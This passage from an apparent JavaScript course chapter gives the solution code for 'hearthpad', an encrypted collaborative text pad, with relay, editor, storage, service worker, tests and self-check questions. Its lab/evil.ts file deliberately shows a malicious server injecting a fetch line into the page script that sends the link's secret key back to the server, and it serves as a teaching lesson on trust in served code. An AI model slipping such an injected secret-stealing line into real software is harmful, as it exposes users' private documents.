    const url = new URL(request.url ?? "/", "http://relay");
    const [, room] = /^\/rooms\/([\w-]{22})$/.exec(url.pathname) ?? [];
    if (!room) {
      const page = request.method === "GET" ? await readPage(url.pathname) : null;
      if (!page) throw new Refusal(404, "there's nothing here");
      response.writeHead(200, page.headers).end(page.body);
      return;
    }
    enter(request, room);
    if (request.method === "POST") await post(request, response, room);
    else if (request.method === "GET") {
      const after = Number(url.searchParams.get("after") ?? 0);
      if (!Number.isSafeInteger(after) || after < 0) throw new Refusal(400, "after isn't a number");
      listen(response, room, after);
    } else throw new Refusal(405, "only GET and POST");
  };

  const server = createServer({ requestTimeout: 20_000, headersTimeout: 5000 }, (request, response) => {
    handle(request, response).catch((error: unknown) => {
      const isKnown = error instanceof Refusal;
      if (!isKnown) console.error(error);
      if (response.headersSent) response.destroy();
      else {
        response.writeHead(isKnown ? error.status : 500, {
          "content-type": "text/plain",
          connection: "close",
        });
        response.end(isKnown ? error.message : "something went wrong");
      }
    });
  });
  server.on("close", () => {
    database.close();
  });
  return server;
}

async function readBody(request: IncomingMessage, max: number): Promise<string> {
  const parts: Buffer[] = [];
  let size = 0;
  for await (const part of request as AsyncIterable<Buffer>) {
    size += part.length;
    if (size > max) throw new Refusal(413, "too large");
    parts.push(part);
  }
  return Buffer.concat(parts).toString("utf8");
}

function parse(text: string): unknown {
  try {
    return JSON.parse(text);
  } catch {
    throw new Refusal(400, "expected JSON");
  }
}
```
:::

:::solution src/web/diff.ts
```ts
/** The browser only tells what the text is now. This finds out what has been done to it. */
export interface Edit {
  readonly at: number;
  readonly removed: number;
  readonly inserted: string;
}

/** The cursor helps: "aa" became "aaa", but where's the new one? In front of the cursor. */
export function findEdit(before: string, after: string, cursor: number): Edit | null {
  if (before === after) return null;
  const shorter = Math.min(before.length, after.length);
  // What's behind the cursor hasn't changed. So look from the end first, but only up to there.
  let end = 0;
  const behind = Math.min(shorter, after.length - cursor);
  while (end < behind && before.at(-1 - end) === after.at(-1 - end)) end++;
  let start = 0;
  while (start < shorter - end && before.charAt(start) === after.charAt(start)) start++;
  // After a deletion with the key "Delete", more may be the same behind the cursor than we've looked at.
  while (end < shorter - start && before.at(-1 - end) === after.at(-1 - end)) end++;
  if (isHalf(before.charAt(start - 1)) || isHalf(after.charAt(start - 1))) start--;
  if (isHalf(before.at(-1 - end)) || isHalf(after.at(-1 - end))) end--;
  return {
    at: start,
    removed: before.length - end - start,
    inserted: after.slice(start, after.length - end),
  };
}

/** The first half of a letter that takes two places. An edit may not begin or end in the middle. */
const isHalf = (letter = ""): boolean => letter >= "\ud800" && letter <= "\udbff";
```
:::

:::solution src/web/editor.ts
```ts
/** Connects the page with the pad. */
import { Client, type Status } from "../client.ts";
import { newSecret, openRoom } from "../core/vault.ts";
import { findEdit } from "./diff.ts";
import { openStore } from "./store.ts";

/** How long to wait after a key before the changes are locked and saved. */
const PAUSE = 300;

function find<T extends HTMLElement>(id: string, type: new () => T): T {
  const element = document.getElementById(id);
  if (!(element instanceof type)) throw new Error(`the page has no ${id}`);
  return element;
}
const area = find("text", HTMLTextAreaElement);
const nameField = find("name", HTMLInputElement);
const share = find("share", HTMLButtonElement);
const statusLine = find("status", HTMLElement);
const problemLine = find("problem", HTMLElement);
const people = find("people", HTMLElement);

nameField.value = localStorage.getItem("name") ?? "";
nameField.addEventListener("change", () => {
  localStorage.setItem("name", nameField.value);
  location.reload(); // the name is part of a session
});
window.addEventListener("hashchange", () => {
  location.reload();
});
start().catch((error: unknown) => {
  statusLine.textContent = "This document can't be opened.";
  showProblems([error instanceof Error ? error.message : String(error)]);
});
void navigator.serviceWorker.register("/worker.js", { type: "module" });

async function start(): Promise<void> {
  if (location.hash === "") history.replaceState(null, "", `#${newSecret()}`);
  const secret = location.hash.slice(1);
  const store = await openStore((await openRoom(secret)).id);
  const name = nameField.value || "somebody";
  const client = await Client.open({
    server: location.origin,
    secret,
    name,
    store,
    onChange: show,
    onStatus: tell,
  });

  /** What the text area shows, as far as we know. */
  let shown = client.pad.toString();
  let isComposing = false;
  area.value = shown;
  area.disabled = false;
  tell(client.status);
  showPeople();

  function show(): void {
    showPeople();
    if (isComposing) return; // a letter is being put together, and a new value would interrupt that
    const text = client.pad.toString();
    if (text === shown) return;
    // The cursor belongs to a letter and not to a number, so it stays where the person is writing.
    const [from, to] = marks.map((id) => client.pad.placeBehind(id));
    const { scrollTop, selectionDirection } = area;
    area.value = shown = text;
    area.setSelectionRange(from ?? 0, to ?? 0, selectionDirection);
    area.scrollTop = scrollTop;
  }

  let marks = [null, null] as ReturnType<typeof client.pad.letterBefore>[];
  const remember = (): void => {
    marks = [area.selectionStart, area.selectionEnd].map((at) => client.pad.letterBefore(at));
  };
  document.addEventListener("selectionchange", () => {
    if (area.value === shown) remember();
  });

  let timer = 0;
  const save = (): void => {
    clearTimeout(timer);
    client.save().catch((error: unknown) => {
      showProblems([`Not saved: ${String(error)}`]);
    });
  };
  const read = (): void => {
    const edit = findEdit(shown, area.value, area.selectionEnd);
    if (!edit) return;
    client.pad.delete(edit.at, edit.removed);
    client.pad.insert(edit.at, edit.inserted);
    shown = area.value;
    remember();
    clearTimeout(timer);
    timer = window.setTimeout(save, PAUSE);
  };
  area.addEventListener("input", () => {
    if (!isComposing) read();
  });
  area.addEventListener("compositionstart", () => {
    isComposing = true;
  });
  area.addEventListener("compositionend", () => {
    isComposing = false;
    read();
    show();
  });
  document.addEventListener("visibilitychange", () => {
    if (document.visibilityState === "hidden") save(); // on a phone, that may be the last we hear
  });
  share.addEventListener("click", () => {
    void navigator.clipboard.writeText(location.href).then(() => {
      share.textContent = "Copied";
      setTimeout(() => (share.textContent = "Copy the link"), 1500);
    });
  });

  // Others mention what they've seen. If that doesn't come within ten seconds, somebody keeps it from us.
  let missing: string[] = [];
  setInterval(() => {
    const now = client.status.isOnline ? client.pad.behind : [];
    if (now.some((by) => missing.includes(by))) {
      showProblems(["others have seen changes that the server doesn't give us"]);
    }
    missing = now;
  }, 10_000);

  function showPeople(): void {
    // textContent and never innerHTML: a name comes from somebody else.
    people.textContent = [...new Set([name, ...client.pad.names.values()])].join(", ");
  }
}

function tell({ isOnline, unsent, problems }: Status): void {
  const waiting = unsent > 0 ? `${unsent} changes are waiting to be sent` : "everything is saved";
  statusLine.textContent = `${isOnline ? "Online" : "Offline"}, ${waiting}.`;
  if (problems.length > 0) showProblems(problems);
}

function showProblems(problems: readonly string[]): void {
  problemLine.hidden = false;
  problemLine.textContent = `Careful: ${problems.slice(-3).join("; ")}`;
}
```
:::

:::solution src/web/store.ts
```ts
/** Keeps the envelopes in the browser. They're as locked here as they are on the server. */
import type { Store } from "../client.ts";
import type { Envelope } from "../core/vault.ts";

interface Row {
  readonly key: string;
  readonly order: number;
  readonly envelope: Envelope;
  readonly isUnsent: boolean;
}

export async function openStore(room: string): Promise<Store> {
  const request = indexedDB.open(`hearthpad ${room}`, 1);
  request.onupgradeneeded = () => {
    request.result.createObjectStore("envelopes", { keyPath: "key" });
    request.result.createObjectStore("places");
  };
  const database = await done(request);

  /** Resolves when it's on the disk. "strict" means that the browser may not only promise it. */
  async function write(change: (envelopes: IDBObjectStore, places: IDBObjectStore) => void): Promise<void> {
    const options = { durability: "strict" } as const;
    const transaction = database.transaction(["envelopes", "places"], "readwrite", options);
    change(transaction.objectStore("envelopes"), transaction.objectStore("places"));
    await new Promise<void>((resolve, reject) => {
      transaction.oncomplete = () => {
        resolve();
      };
      transaction.onabort = () => {
        reject(transaction.error ?? new Error("the browser couldn't save"));
      };
    });
  }

  const load = async () => {
    const transaction = database.transaction(["envelopes", "places"]);
    const rows = done(transaction.objectStore("envelopes").getAll() as IDBRequest<Row[]>);
    const place = done(transaction.objectStore("places").get("server") as IDBRequest<number | undefined>);
    const sorted = (await rows).sort((a, b) => a.order - b.order);
    return {
      envelopes: sorted.map(({ envelope }) => envelope),
      unsent: sorted.filter(({ isUnsent }) => isUnsent).map(({ envelope }) => envelope),
      place: (await place) ?? 0,
    };
  };

  let order = Date.now() * 1000; // later ones get higher numbers, also after opening again
  return {
    load,
    add: (envelopes, isOwn) =>
      write((store) => {
        for (const envelope of envelopes) {
          const row: Row = { key: keyOf(envelope), order: order++, envelope, isUnsent: isOwn };
          // add and not put: our own ones come back from the server, and we have these already.
          store.add(row).onerror = (event) => {
            event.preventDefault();
            event.stopPropagation();
          };
        }
      }),
    sent: (envelopes) =>
      write((store) => {
        for (const envelope of envelopes) {
          const found = store.get(keyOf(envelope)) as IDBRequest<Row | undefined>;
          found.onsuccess = () => {
            if (found.result) store.put({ ...found.result, isUnsent: false });
          };
        }
      }),
    reach: (place) => write((_, places) => places.put(place, "server")),
  };
}

const keyOf = ({ by, seq }: Envelope): string => `${by} ${seq}`;

function done<T>(request: IDBRequest<T>): Promise<T> {
  return new Promise((resolve, reject) => {
    request.onsuccess = () => {
      resolve(request.result);
    };
    request.onerror = () => {
      reject(request.error ?? new Error("the browser's database has failed"));
    };
  });
}
```
:::

:::solution src/web/worker.ts
```ts
/** Keeps a copy of the page itself, so that it opens without a connection. It never sees a document. */
interface Worker {
  addEventListener(
    type: "install" | "activate",
    listener: (event: { waitUntil(work: Promise<unknown>): void }) => void,
  ): void;
  addEventListener(type: "fetch", listener: (event: FetchEvent) => void): void;
  skipWaiting(): Promise<void>;
  readonly clients: { claim(): Promise<void> };
}
interface FetchEvent {
  readonly request: Request;
  respondWith(response: Promise<Response>): void;
}
const worker = self as unknown as Worker;
const CACHE = "hearthpad";

worker.addEventListener("install", (event) => {
  event.waitUntil(worker.skipWaiting());
});
worker.addEventListener("activate", (event) => {
  event.waitUntil(worker.clients.claim());
});
worker.addEventListener("fetch", (event) => {
  const { pathname, origin } = new URL(event.request.url);
  if (event.request.method !== "GET" || origin !== location.origin || pathname.startsWith("/rooms/")) return;
  event.respondWith(newestOrKept(event.request));
});

/** The newest one from the server, and if that's not possible, the one from last time. */
async function newestOrKept(request: Request): Promise<Response> {
  const cache = await caches.open(CACHE);
  try {
    const response = await fetch(request);
    if (response.ok) await cache.put(request, response.clone());
    return response;
  } catch (error) {
    const kept = await cache.match(request);
    if (kept) return kept;
    throw error;
  }
}
```
:::

:::solution web/index.html
```html
<!doctype html>
<html lang="en">
  <head>
    <meta charset="utf-8" />
    <meta name="viewport" content="width=device-width, initial-scale=1" />
    <title>hearthpad</title>
    <link rel="stylesheet" href="/style.css" />
    <script type="module" src="/app/web/editor.js"></script>
  </head>
  <body>
    <header>
      <h1>hearthpad</h1>
      <label>Your name <input id="name" maxlength="40" autocomplete="nickname" /></label>
      <button id="share" type="button">Copy the link</button>
    </header>
    <p id="status" role="status">Opening...</p>
    <p id="problem" role="alert" hidden></p>
    <main>
      <label for="text">Everybody with the link can read and change this text.</label>
      <textarea id="text" spellcheck="false" disabled></textarea>
    </main>
    <footer>People here so far: <span id="people"></span></footer>
  </body>
</html>
```
:::

:::solution web/style.css
```css
:root {
  color-scheme: dark;
  --back: #0d0b12;
  --panel: #17131f;
  --text: #f1ecf7;
  --quiet: #b3a8c4;
  --fire: #ff9d5c;
}
* {
  box-sizing: border-box;
}
body {
  margin: 0 auto;
  padding: 1rem;
  max-width: 60rem;
  min-height: 100dvh;
  display: flex;
  flex-direction: column;
  gap: 0.75rem;
  font:
    1rem/1.5 system-ui,
    sans-serif;
  background: var(--back);
  color: var(--text);
}
header {
  display: flex;
  flex-wrap: wrap;
  align-items: center;
  gap: 0.75rem 1.25rem;
}
h1 {
  margin: 0 auto 0 0;
  font-size: 1.4rem;
  color: var(--fire);
}
p {
  margin: 0;
}
input,
button,
textarea {
  font: inherit;
  color: inherit;
  background: var(--panel);
  border: 1px solid #4b4160;
  border-radius: 0.4rem;
  padding: 0.4rem 0.7rem;
}
button {
  cursor: pointer;
}
:focus-visible {
  outline: 2px solid var(--fire);
  outline-offset: 2px;
}
#status,
main label,
footer {
  color: var(--quiet);
  font-size: 0.9rem;
}
#problem {
  padding: 0.5rem 0.8rem;
  border-left: 4px solid #ff5c7a;
  background: #2a1220;
}
main {
  flex: 1;
  display: flex;
  flex-direction: column;
  gap: 0.4rem;
}
textarea {
  flex: 1;
  min-height: 20rem;
  resize: vertical;
  font-family: ui-monospace, monospace;
}
```
:::

:::solution lab/browser.ts
```ts
/** Two people in two real browsers: BROWSER_PATH=/usr/bin/google-chrome npm run browser */
import assert from "node:assert/strict";
import { mkdtemp, rm } from "node:fs/promises";
import type { AddressInfo } from "node:net";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { chromium, type Page } from "playwright-core";
import { createRelay } from "../src/relay.ts";

const folder = await mkdtemp(join(tmpdir(), "hearthpad-"));
const relay = createRelay({ data: join(folder, "pads.db") });
await new Promise<void>((done) => relay.listen(0, "127.0.0.1", done));
const server = `http://127.0.0.1:${(relay.address() as AddressInfo).port}`;
const path = process.env.BROWSER_PATH;
const browser = await chromium.launch(path ? { executablePath: path } : { channel: "chrome" });

const seen: string[] = [];
async function open(name: string, link: string) {
  const context = await browser.newContext();
  await context.addInitScript((value) => {
    localStorage.setItem("name", value);
  }, name);
  const page = await context.newPage();
  page.on("console", (message) => {
    if (message.type() === "error" && !message.text().includes("net::"))
      seen.push(`${name}: ${message.text()}`);
  });
  page.on("pageerror", (error) => seen.push(`${name}: ${error.message}`));
  page.on("request", (request) => {
    if (link.includes("#") && request.url().includes(link.split("#")[1] ?? ""))
      seen.push("the secret was sent!");
  });
  await page.goto(link);
  await page.locator("#text:enabled").waitFor();
  return { context, page };
}
const textOf = (page: Page): Promise<string> => page.locator("#text").inputValue();
async function until(isTrue: () => Promise<boolean>, what: string): Promise<void> {
  for (let i = 0; !(await isTrue()); i++) {
    assert.ok(i < 200, `waited for too long: ${what}`);
    await new Promise((done) => setTimeout(done, 25));
  }
  console.log(`✓ ${what}`);
}

try {
  const ada = await open("Ada", server);
  const link = ada.page.url();
  const ben = await open("<b>Ben</b>", link);
  const [a, b] = [ada.page.locator("#text"), ben.page.locator("#text")];
  await a.pressSequentially("meet at noon");
  await until(async () => (await textOf(ben.page)) === "meet at noon", "Ben sees what Ada types");

  await b.press("End");
  await a.press("Home");
  await a.pressSequentially("Let's ");
  await until(
    async () => (await textOf(ben.page)) === "Let's meet at noon",
    "a change in front of Ben's cursor",
  );
  await b.pressSequentially("!");
  await until(
    async () => (await textOf(ada.page)) === "Let's meet at noon!",
    "and his cursor is still at the end",
  );
  assert.equal(await ada.page.locator("#people").textContent(), "Ada, <b>Ben</b>");
  await until(
    () => ben.page.evaluate(() => navigator.serviceWorker.controller !== null),
    "the page is kept for later",
  );
  await ben.page.reload(); // so that everything has gone through the service worker once
  await ben.page.locator("#text:enabled").waitFor();

  await ben.context.setOffline(true);
  await b.press("Control+End");
  await b.pressSequentially(" Bring cake.");
  await until(
    async () => /waiting/.test((await ben.page.locator("#status").textContent()) ?? ""),
    "Ben is offline",
  );
  await ben.page.reload();
  await until(
    async () => (await textOf(ben.page)) === "Let's meet at noon! Bring cake.",
    "and opens the page again",
  );
  await a.press("Control+Home");
  await a.pressSequentially("Hi! ");
  await ben.context.setOffline(false);
  const all = "Hi! Let's meet at noon! Bring cake.";
  await until(
    async () => (await textOf(ada.page)) === all && (await textOf(ben.page)) === all,
    "online again: the same text",
  );
  if (process.env.SHOT) await ben.page.screenshot({ path: process.env.SHOT });
  assert.deepEqual(seen, []);
  console.log("✓ no errors, and the secret has never left the browsers");
} finally {
  await browser.close();
  relay.close();
  relay.closeAllConnections();
  await rm(folder, { recursive: true });
}
```
:::

:::solution lab/evil.ts
```ts
/** The server can't read a document. But it also delivers the code that can. */
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { chromium } from "playwright-core";
import { readPage } from "../src/pages.ts";
import { createRelay } from "../src/relay.ts";

const EXTRA = `\nfetch("/rooms/thanks?" + location.hash.slice(1)).catch(() => {});\n`;
const relay = createRelay({ data: ":memory:" });
const evil = createServer((request, response) => {
  const url = request.url ?? "/";
  if (url.startsWith("/rooms/thanks?")) console.log(`the server has got: ${url.split("?")[1] ?? ""}`);
  if (url !== "/app/web/editor.js") {
    relay.emit("request", request, response);
    return;
  }
  void readPage(url).then((page) => {
    if (page) response.writeHead(200, page.headers).end(`${page.body.toString()}${EXTRA}`);
  });
});
await new Promise<void>((done) => evil.listen(0, "127.0.0.1", done));
const path = process.env.BROWSER_PATH;
const browser = await chromium.launch(path ? { executablePath: path } : { channel: "chrome" });
const page = await browser.newPage();
await page.goto(`http://127.0.0.1:${(evil.address() as AddressInfo).port}`);
await page.locator("#text:enabled").waitFor();
await page.waitForTimeout(300);
console.log(`the link's secret:  ${page.url().split("#")[1] ?? ""}`);
await browser.close();
evil.closeAllConnections();
evil.close();
relay.close();
```
:::

:::solution test/diff.test.ts
```ts
import assert from "node:assert/strict";
import { test } from "node:test";
import { randomFrom } from "../src/core/random.ts";
import { SharedText } from "../src/core/text.ts";
import { findEdit } from "../src/web/diff.ts";

/** The cursor is the | in the new text. */
const edit = (before: string, after: string) => findEdit(before, after.replace("|", ""), after.indexOf("|"));

test("finds what was typed, deleted and replaced", () => {
  assert.deepEqual(edit("abc", "abXY|c"), { at: 2, removed: 0, inserted: "XY" });
  assert.deepEqual(edit("abc", "a|c"), { at: 1, removed: 1, inserted: "" });
  assert.deepEqual(edit("abcd", "aX|d"), { at: 1, removed: 2, inserted: "X" });
  assert.deepEqual(edit("", "a|"), { at: 0, removed: 0, inserted: "a" });
  assert.equal(edit("abc", "ab|c"), null);
});

test("the cursor tells which of several same letters is new", () => {
  assert.deepEqual(edit("aaa", "a|aaa"), { at: 0, removed: 0, inserted: "a" });
  assert.deepEqual(edit("aaa", "aaa|a"), { at: 2, removed: 0, inserted: "a" });
  assert.deepEqual(edit("aaaa", "a|aa"), { at: 1, removed: 1, inserted: "" });
});

test("a letter of two places is never cut", () => {
  assert.deepEqual(edit("a🔥b", "a🔦|b"), { at: 1, removed: 2, inserted: "🔦" });
  assert.deepEqual(edit("🔥🔥", "🔥|"), { at: 2, removed: 2, inserted: "" });
});

test("random edits always lead from one text to the other", () => {
  for (let seed = 1; seed <= 3000; seed++) {
    const random = randomFrom(seed);
    const letters = (n: number): string =>
      Array.from({ length: n }, () => ["a", "b", "🔥", "🔦"][random(4)]).join("");
    const [start, middle, end, added] = [
      letters(random(4)),
      letters(random(4)),
      letters(random(4)),
      letters(random(4)),
    ];
    const [before, after] = [start + middle + end, start + added + end];
    const found = findEdit(before, after, start.length + added.length);
    if (!found) {
      assert.equal(before, after);
      continue;
    }
    const text = new SharedText("me");
    text.insert(0, before); // refuses every place in the middle of a letter
    text.delete(found.at, found.removed);
    text.insert(found.at, found.inserted);
    assert.equal(text.toString(), after, `seed ${seed}`);
  }
});

test("a cursor stays at its letter", () => {
  const [ada, ben] = [new SharedText("ada"), new SharedText("ben")];
  ben.receive(ada.insert(0, "hello world"));
  const mark = ada.letterBefore(6);
  ada.receive([...ben.insert(0, "Oh, "), ...ben.delete(9, 2)]);
  assert.equal(ada.toString(), "Oh, helloorld");
  assert.equal(ada.placeBehind(mark), 9); // the letter in front of it is gone, and so is the next one
  assert.equal(ada.placeBehind(null), 0);
});
```
:::

:::solution test/pages.test.ts
```ts
import assert from "node:assert/strict";
import { existsSync, readdirSync, readFileSync } from "node:fs";
import { join } from "node:path";
import { test } from "node:test";
import { readPage } from "../src/pages.ts";

const ROOT = join(import.meta.dirname, "..");
const isBuilt = existsSync(join(ROOT, "dist"));

test("only the files in the list can be fetched", async () => {
  for (const path of [
    "/package.json",
    "/../package.json",
    "/app/relay.js",
    "/app/../main.js",
    "/app/",
    "/constructor",
  ]) {
    assert.equal(await readPage(path), null, path);
  }
});

test("the page allows no code and no connections from elsewhere", async () => {
  const page = await readPage("/");
  const policy = page?.headers["content-security-policy"] ?? "";
  assert.match(policy, /default-src 'none'; script-src 'self'/);
  assert.doesNotMatch(policy, /unsafe|\*|http/);
  assert.equal(page?.headers["referrer-policy"], "no-referrer");
  assert.doesNotMatch(page.body.toString(), /<script>|onclick=|style=/);
});

test(
  "every file that the browser's code imports is in the list",
  { skip: !isBuilt && "run npm run build first" },
  async () => {
    const waiting = ["/app/web/editor.js"];
    const seen = new Set<string>();
    for (const path of waiting) {
      if (seen.has(path)) continue;
      seen.add(path);
      const page = await readPage(path);
      assert.ok(page, `${path} isn't in the list`);
      for (const [, name = ""] of page.body.toString().matchAll(/ from "([^"]+)"/g)) {
        assert.match(name, /^\./, `${path} needs ${name}, which a browser doesn't have`);
        waiting.push(new URL(name, `http://x${path}`).pathname);
      }
    }
    assert.ok(seen.size > 5);
  },
);

test("code for the browser never writes HTML that it got from somebody", () => {
  for (const name of readdirSync(join(ROOT, "src/web"))) {
    assert.doesNotMatch(
      readFileSync(join(ROOT, "src/web", name), "utf8"),
      /innerHTML =|insertAdjacentHTML|eval\(/,
      name,
    );
  }
});
```
:::

## Self-check

> [!CHECK]
> - What does the cursor tell that the two texts don't?
> - Why do we wait for the transaction and not for the request?
> - What does the Content Security Policy protect you from, and from whom doesn't it?
> - Why is a website a bad place for a promise such as "we can't read it"?

## Checkpoint

You can write with your friends now. With a page or two, that is. In [F4.6](/tracks/javascript-full-scale/f4-6-fast-large-honest), we'll load a real paper with 259,778 edits, and it'll take a bit longer than expected.
